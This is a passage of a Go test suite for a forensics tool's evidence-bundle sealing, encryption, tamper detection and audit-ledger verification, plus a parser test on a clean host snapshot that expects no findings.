		t.Fatalf("CollectFromFixture: %v", err)
	}

	tmpDir := t.TempDir()
	vault := fastTestVault(t, filepath.Join(tmpDir, "vault.enc"), "correct-horse-battery-staple")
	ledgerPath := filepath.Join(tmpDir, "audit-ledger.jsonl")
	ledger, err := security.OpenLedger(ledgerPath)
	if err != nil {
		t.Fatalf("OpenLedger: %v", err)
	}

	// 1. Happy path: Seal unencrypted .kyuu-evidence.tar.gz with Vault-managed Ed25519 key & Ledger anchoring.
	sealed, err := SealEvidenceBundle(BundleOptions{
		BundleID:       "11111111-2222-4333-8444-555555555555",
		TargetID:       "prod-web-01",
		OutputDir:      filepath.Join(tmpDir, "bundles"),
		Snapshot:       snap,
		Vault:          vault,
		Ledger:         ledger,
		CollectorActor: "kyuu-dfir-test",
		ChainOfCustody: map[string]string{
			"incident_ticket": "INC-2026-042",
		},
	})
	if err != nil {
		t.Fatalf("SealEvidenceBundle: %v", err)
	}
	if !strings.HasSuffix(sealed.BundlePath, ".kyuu-evidence.tar.gz") {
		t.Fatalf("expected .kyuu-evidence.tar.gz suffix, got %s", sealed.BundlePath)
	}
	if sealed.LedgerEntry == nil || sealed.LedgerEntry.Action != LedgerActionBundleSealed {
		t.Fatalf("expected anchored LedgerEntry with action %s, got %+v", LedgerActionBundleSealed, sealed.LedgerEntry)
	}

	// Inspect raw archive contents directly to confirm required files & zero plaintext secret leakage.
	rawArchive, err := os.ReadFile(sealed.BundlePath)
	if err != nil {
		t.Fatalf("ReadFile(%s): %v", sealed.BundlePath, err)
	}
	gzr, err := gzip.NewReader(bytes.NewReader(rawArchive))
	if err != nil {
		t.Fatalf("gzip.NewReader: %v", err)
	}
	tr := tar.NewReader(gzr)
	seenEntries := make(map[string]bool)
	for {
		hdr, nErr := tr.Next()
		if errors.Is(nErr, io.EOF) {
			break
		}
		if nErr != nil {
			t.Fatalf("tar.Next: %v", nErr)
		}
		seenEntries[hdr.Name] = true
		body, _ := io.ReadAll(tr)
		for _, secret := range plantedSecrets {
			if strings.Contains(string(body), secret) {
				t.Fatalf("archived file %q leaked secret %q", hdr.Name, secret)
			}
		}
	}
	_ = gzr.Close()

	for _, mustHave := range []string{
		"artifacts/meta.raw",
		"artifacts/processes.raw",
		"artifacts/network_sockets.raw",
		"artifacts/kernel_ebpf.raw",
		"artifacts/persistence.raw",
		"artifacts/container_diffs.raw",
		"artifacts/auth_timeline.raw",
		"artifacts/ai_services.raw",
		"snapshot.json",
		"timeline.json",
		"stix21.json",
		"manifest.json",
		"manifest.sig",
	} {
		if !seenEntries[mustHave] {
			t.Fatalf("expected archive to contain %q (found=%v)", mustHave, seenEntries)
		}
	}

	// Verify with explicit PublicKey AND with Vault auto-loaded PublicKey AND with Ledger verification.
	rep, err := VerifyEvidenceBundle(sealed.BundlePath, sealed.PublicKey, nil)
	if err != nil || !rep.Valid {
		t.Fatalf("VerifyEvidenceBundle(explicit pubKey): report=%+v err=%v", rep, err)
	}
	repWithLedger, err := VerifyEvidenceBundleWithLedger(sealed.BundlePath, nil, vault, ledger)
	if err != nil || !repWithLedger.Valid || !repWithLedger.LedgerVerified {
		t.Fatalf("VerifyEvidenceBundleWithLedger(vault key + ledger): report=%+v err=%v", repWithLedger, err)
	}
	if repWithLedger.MerkleRoot != sealed.MerkleRoot || repWithLedger.ManifestSHA256 != sealed.ManifestSHA256 {
		t.Fatalf("report digest mismatch: got merkle=%s, want %s", repWithLedger.MerkleRoot, sealed.MerkleRoot)
	}

	// Sealing a second bundle with the same Vault must reuse the stored Ed25519 signing keypair.
	sealedReuse, err := SealEvidenceBundle(BundleOptions{
		OutputDir: filepath.Join(tmpDir, "bundles"),
		Snapshot:  snap,
		Vault:     vault,
	})
	if err != nil {
		t.Fatalf("SealEvidenceBundle (key reuse): %v", err)
	}
	if sealedReuse.PubKeyFingerprint != sealed.PubKeyFingerprint {
		t.Fatalf("expected Vault Ed25519 signing key to be reused across bundles: %s vs %s",
			sealedReuse.PubKeyFingerprint, sealed.PubKeyFingerprint)
	}

	// 2. Encrypted bundle round-trip (.kyuu-evidence.tar.gz.enc via security.Vault.EncryptBlob).
	if _, err := SealEvidenceBundle(BundleOptions{
		OutputDir:     filepath.Join(tmpDir, "bundles"),
		Snapshot:      snap,
		EncryptAtRest: true,
		Vault:         nil,
	}); !errors.Is(err, ErrVaultRequired) {
		t.Fatalf("expected ErrVaultRequired when EncryptAtRest=true without Vault, got %v", err)
	}

	sealedEnc, err := SealEvidenceBundle(BundleOptions{
		BundleID:      "aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee",
		TargetID:      "prod-web-01",
		OutputDir:     filepath.Join(tmpDir, "bundles"),
		Snapshot:      snap,
		Vault:         vault,
		EncryptAtRest: true,
		Ledger:        ledger,
	})
	if err != nil {
		t.Fatalf("SealEvidenceBundle(EncryptAtRest): %v", err)
	}
	if !sealedEnc.Encrypted || !strings.HasSuffix(sealedEnc.BundlePath, ".kyuu-evidence.tar.gz.enc") {
		t.Fatalf("expected encrypted .enc bundle, got encrypted=%v path=%s", sealedEnc.Encrypted, sealedEnc.BundlePath)
	}

	rawEncBytes, err := os.ReadFile(sealedEnc.BundlePath)
	if err != nil {
		t.Fatalf("ReadFile(enc): %v", err)
	}
	// Ensure raw logs/filenames inside the tar.gz are NOT visible in plaintext on disk.
	if bytes.Contains(rawEncBytes, []byte("9b1deb4d-3b7d-4bad-9bdd-2b0d7b3dcb6d")) ||
		bytes.Contains(rawEncBytes, []byte("libhide.so")) {
		t.Fatalf("encrypted bundle leaked plaintext host forensic content at rest")
	}

	if _, err := VerifyEvidenceBundle(sealedEnc.BundlePath, sealedEnc.PublicKey, nil); !errors.Is(err, ErrVaultRequired) {
		t.Fatalf("expected ErrVaultRequired verifying encrypted bundle without Vault, got %v", err)
	}
	wrongVault := fastTestVault(t, filepath.Join(tmpDir, "wrong-vault.enc"), "wrong-passphrase")
	if _, err := VerifyEvidenceBundle(sealedEnc.BundlePath, sealedEnc.PublicKey, wrongVault); !errors.Is(err, ErrBundleTampered) {
		t.Fatalf("expected ErrBundleTampered verifying encrypted bundle with wrong Vault key, got %v", err)
	}

	repEnc, err := VerifyEvidenceBundleWithLedger(sealedEnc.BundlePath, sealedEnc.PublicKey, vault, ledger)
	if err != nil || !repEnc.Valid || !repEnc.Encrypted || !repEnc.LedgerVerified {
		t.Fatalf("VerifyEvidenceBundleWithLedger(encrypted): rep=%+v err=%v", repEnc, err)
	}

	// Tamper 1 byte of encrypted bundle AAD (`target_id`) -> GCM authentication must fail.
	tamperedEncPath := filepath.Join(tmpDir, "tampered.kyuu-evidence.tar.gz.enc")
	tamperedEncBytes := bytes.Replace(rawEncBytes, []byte(`"prod-web-01"`), []byte(`"prod-web-02"`), 1)
	if err := os.WriteFile(tamperedEncPath, tamperedEncBytes, 0o600); err != nil {
		t.Fatalf("WriteFile(tamperedEncPath): %v", err)
	}
	if _, err := VerifyEvidenceBundle(tamperedEncPath, sealedEnc.PublicKey, vault); !errors.Is(err, ErrBundleTampered) {
		t.Fatalf("expected ErrBundleTampered on AAD-tampered encrypted bundle, got %v", err)
	}

	// 3. Tampered artifact detection (1-byte flip in snapshot.json, 1-byte flip in raw artifact, missing artifact, extra artifact).
	t.Run("1-byte tamper in snapshot.json", func(t *testing.T) {
		p := filepath.Join(tmpDir, "tamper-snap.tar.gz")
		mutateTarGzArchive(t, sealed.BundlePath, p, func(files map[string][]byte) {
			b := append([]byte(nil), files["snapshot.json"]...)
			b[10] ^= 0x01
			files["snapshot.json"] = b
		})
		if _, err := VerifyEvidenceBundle(p, sealed.PublicKey, nil); !errors.Is(err, ErrBundleTampered) {
			t.Fatalf("expected ErrBundleTampered on 1-byte snapshot.json edit, got %v", err)
		}
	})

	t.Run("1-byte tamper in artifacts/processes.raw", func(t *testing.T) {
		p := filepath.Join(tmpDir, "tamper-raw.tar.gz")
		mutateTarGzArchive(t, sealed.BundlePath, p, func(files map[string][]byte) {
			b := append([]byte(nil), files["artifacts/processes.raw"]...)
			b[len(b)/2] ^= 0x01
			files["artifacts/processes.raw"] = b
		})
		if _, err := VerifyEvidenceBundle(p, sealed.PublicKey, nil); !errors.Is(err, ErrBundleTampered) {
			t.Fatalf("expected ErrBundleTampered on 1-byte raw section edit, got %v", err)
		}
	})

	t.Run("deleted manifested artifact", func(t *testing.T) {
		p := filepath.Join(tmpDir, "tamper-missing.tar.gz")
		mutateTarGzArchive(t, sealed.BundlePath, p, func(files map[string][]byte) {
			delete(files, "artifacts/persistence.raw")
		})
		if _, err := VerifyEvidenceBundle(p, sealed.PublicKey, nil); !errors.Is(err, ErrBundleTampered) {
			t.Fatalf("expected ErrBundleTampered on missing artifact, got %v", err)
		}
	})

	t.Run("injected unmanifested artifact", func(t *testing.T) {
		p := filepath.Join(tmpDir, "tamper-extra.tar.gz")
		mutateTarGzArchive(t, sealed.BundlePath, p, func(files map[string][]byte) {
			files["artifacts/injected.raw"] = []byte("planted=1\n")
		})
		if _, err := VerifyEvidenceBundle(p, sealed.PublicKey, nil); !errors.Is(err, ErrBundleTampered) {
			t.Fatalf("expected ErrBundleTampered on injected extra artifact, got %v", err)
		}
	})

	// 4. Tampered manifest.json, tampered manifest.sig, and wrong Ed25519 public key detection.
	t.Run("1-byte tamper in manifest.json invalidates Ed25519 signature", func(t *testing.T) {
		p := filepath.Join(tmpDir, "tamper-manifest.tar.gz")
		mutateTarGzArchive(t, sealed.BundlePath, p, func(files map[string][]byte) {
			files["manifest.json"] = bytes.Replace(files["manifest.json"], []byte("INC-2026-042"), []byte("INC-2026-999"), 1)
		})
		if _, err := VerifyEvidenceBundle(p, sealed.PublicKey, nil); !errors.Is(err, ErrInvalidSignature) {
			t.Fatalf("expected ErrInvalidSignature on tampered manifest.json, got %v", err)
		}
	})

	t.Run("1-byte tamper in manifest.sig", func(t *testing.T) {
		p := filepath.Join(tmpDir, "tamper-sig.tar.gz")
		mutateTarGzArchive(t, sealed.BundlePath, p, func(files map[string][]byte) {
			sig := append([]byte(nil), files["manifest.sig"]...)
			if sig[0] == 'a' {
				sig[0] = 'b'
			} else {
				sig[0] = 'a'
			}
			files["manifest.sig"] = sig
		})
		if _, err := VerifyEvidenceBundle(p, sealed.PublicKey, nil); !errors.Is(err, ErrInvalidSignature) {
			t.Fatalf("expected ErrInvalidSignature on tampered manifest.sig, got %v", err)
		}
	})

	t.Run("wrong Ed25519 public key rejected", func(t *testing.T) {
		otherPub, _, err := ed25519.GenerateKey(rand.Reader)
		if err != nil {
			t.Fatalf("GenerateKey: %v", err)
		}
		if _, err := VerifyEvidenceBundle(sealed.BundlePath, otherPub, nil); !errors.Is(err, ErrInvalidSignature) {
			t.Fatalf("expected ErrInvalidSignature with wrong public key, got %v", err)
		}
	})

	// 5. Missing & tampered Ledger anchor detection.
	t.Run("unanchored ledger rejected", func(t *testing.T) {
		emptyLedger, err := security.OpenLedger(filepath.Join(tmpDir, "empty-ledger.jsonl"))
		if err != nil {
			t.Fatalf("OpenLedger: %v", err)
		}
		if _, err := VerifyEvidenceBundleWithLedger(sealed.BundlePath, sealed.PublicKey, nil, emptyLedger); !errors.Is(err, ErrLedgerAnchorMissing) {
			t.Fatalf("expected ErrLedgerAnchorMissing on empty ledger, got %v", err)
		}
	})

	t.Run("tampered audit ledger hash-chain rejected", func(t *testing.T) {
		rawLedger, err := os.ReadFile(ledgerPath)
		if err != nil {
			t.Fatalf("ReadFile(ledgerPath): %v", err)
		}
		corrupted := bytes.Replace(rawLedger, []byte("kyuu-dfir-test"), []byte("evil-dfir-test"), 1)
		corruptedPath := filepath.Join(tmpDir, "corrupted-ledger.jsonl")
		if err := os.WriteFile(corruptedPath, corrupted, 0o600); err != nil {
			t.Fatalf("WriteFile(corruptedPath): %v", err)
		}
		// OpenLedger itself verifies the hash chain on open!
		if _, err := security.OpenLedger(corruptedPath); !errors.Is(err, security.ErrLedgerTampered) {
			t.Fatalf("expected security.ErrLedgerTampered on tampered ledger file, got %v", err)
		}
	})
}

func TestCleanSnapshotAndFallbackParsers(t *testing.T) {
	rawStream := strings.Join([]string{
		"===KYUU_FORENSIC:meta===",
		"collector_version=1.0.0",
		"hostname=clean-node-01",
		"boot_id=123e4567-e89b-12d3-a456-426614174000",
		"uname=Linux clean-node-01 6.8.0 x86_64",
		"started_at=2026-12-09T12:00:00Z",
		"completed_at=2026-12-09T12:00:01Z",
		"===KYUU_FORENSIC:processes===",
		"PROC\tpid=1\tppid=0\tuid=0\tuser=root\tstart=unknown\tetime=10-00:00:00\tcomm=systemd\texe=/usr/lib/systemd/systemd\tflags=none\tsha256=none\targs=/sbin/init",
		"PROC\tpid=500\tppid=1\tuid=0\tuser=root\tstart=unknown\tetime=10-00:00:00\tcomm=sshd\texe=/usr/sbin/sshd\tflags=none\tsha256=none\targs=/usr/sbin/sshd -D",
		"PROC\tpid=600\tppid=1\tuid=100\tuser=python\tstart=unknown\tetime=02:00:00\tcomm=python3\texe=/usr/bin/python3.12\tflags=none\tsha256=none\targs=/usr/bin/python3 app.py",
		"PROC\tpid=601\tppid=600\tuid=100\tuser=python\tstart=unknown\tetime=01:59:00\tcomm=python3\texe=/usr/bin/python3.12\tflags=none\tsha256=none\targs=/usr/bin/python3 worker.py",
		"===KYUU_FORENSIC:network_sockets===",
		"[connections]",
		"Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name",
		"tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      500/sshd",
		"tcp        0      0 10.0.0.10:22            192.0.2.15:54321        ESTABLISHED 500/sshd",
		"tcp        0      0 10.0.0.10:42100         10.0.0.20:5432          ESTABLISHED 601/python3",
		"[neighbors]",
		"IP address       HW type     Flags       HW address            Mask     Device",
		"10.0.0.1         0x1         0x2         aa:bb:cc:dd:ee:ff     *        eth0",
		"===KYUU_FORENSIC:kernel_ebpf===",
		"[kernel_modules]",
		"Module                  Size  Used by",
		"overlay               151552  2",
		"[ebpf_programs]",
		"===KYUU_FORENSIC:persistence===",
		"[ld_so_preload]",
		"[cron]",
		"CRON_FILE\tpath=/etc/crontab\tsha256=deadbeef",
		"CRON_ENTRY\tpath=/etc/crontab\tentry=17 * * * * root cd / && run-parts --report /etc/cron.hourly",
		"===KYUU_FORENSIC:container_diffs===",
		"===KYUU_FORENSIC:auth_timeline===",
		"[auth_events]",
		"Dec  9 11:58:01 clean-node-01 sshd[500]: Accepted publickey for ops from 192.0.2.15 port 54321 ssh2",
		"Dec  9 11:59:00 clean-node-01 sudo[520]: ops : TTY=pts/0 ; PWD=/var/www/app ; USER=root ; COMMAND=/usr/bin/systemctl status app",
		"[file_timestamps]",
		"MACB\tpath=/etc/passwd\tmtime=1796817000\tctime=1796817000\tmode=644\tuid=0\tgid=0\tsize=1200",
		"===KYUU_FORENSIC:end===",
	}, "\n")

	snap, facts, err := ParseForensicStream("clean-node-01", rawStream)
	if err != nil {
		t.Fatalf("ParseForensicStream: %v", err)
	}
	if len(facts) == 0 {
		t.Fatalf("expected non-empty facts on clean snapshot")
	}
	if len(snap.Sockets) != 3 || len(snap.Neighbors) != 1 || snap.Neighbors[0].MAC != "aa:bb:cc:dd:ee:ff" {
		t.Fatalf("unexpected netstat/arp parsing result: sockets=%+v neighbors=%+v", snap.Sockets, snap.Neighbors)
	}
	if len(snap.AuthEvents) != 2 || !strings.Contains(snap.AuthEvents[1].Detail, "PWD=/var/www/app") {
		t.Fatalf("expected syslog timestamps and PWD=/var/www/app preserved in sudo log, got %+v", snap.AuthEvents)
	}

	res := AnalyzeSnapshot(snap)
	if len(res.Findings) != 0 {
		t.Fatalf("expected 0 false-positive findings on clean host snapshot, got %d: %+v", len(res.Findings), res.Findings)
	}

	stixBytes, err := ExportSTIX21("clean-case", res)
	if err != nil {
		t.Fatalf("ExportSTIX21(clean): %v", err)
	}
	var stixDoc map[string]any
	if err := json.Unmarshal(stixBytes, &stixDoc); err != nil || stixDoc["type"] != "bundle" {
		t.Fatalf("expected valid STIX 2.1 bundle on clean snapshot: err=%v doc=%v", err, stixDoc)
	}
}
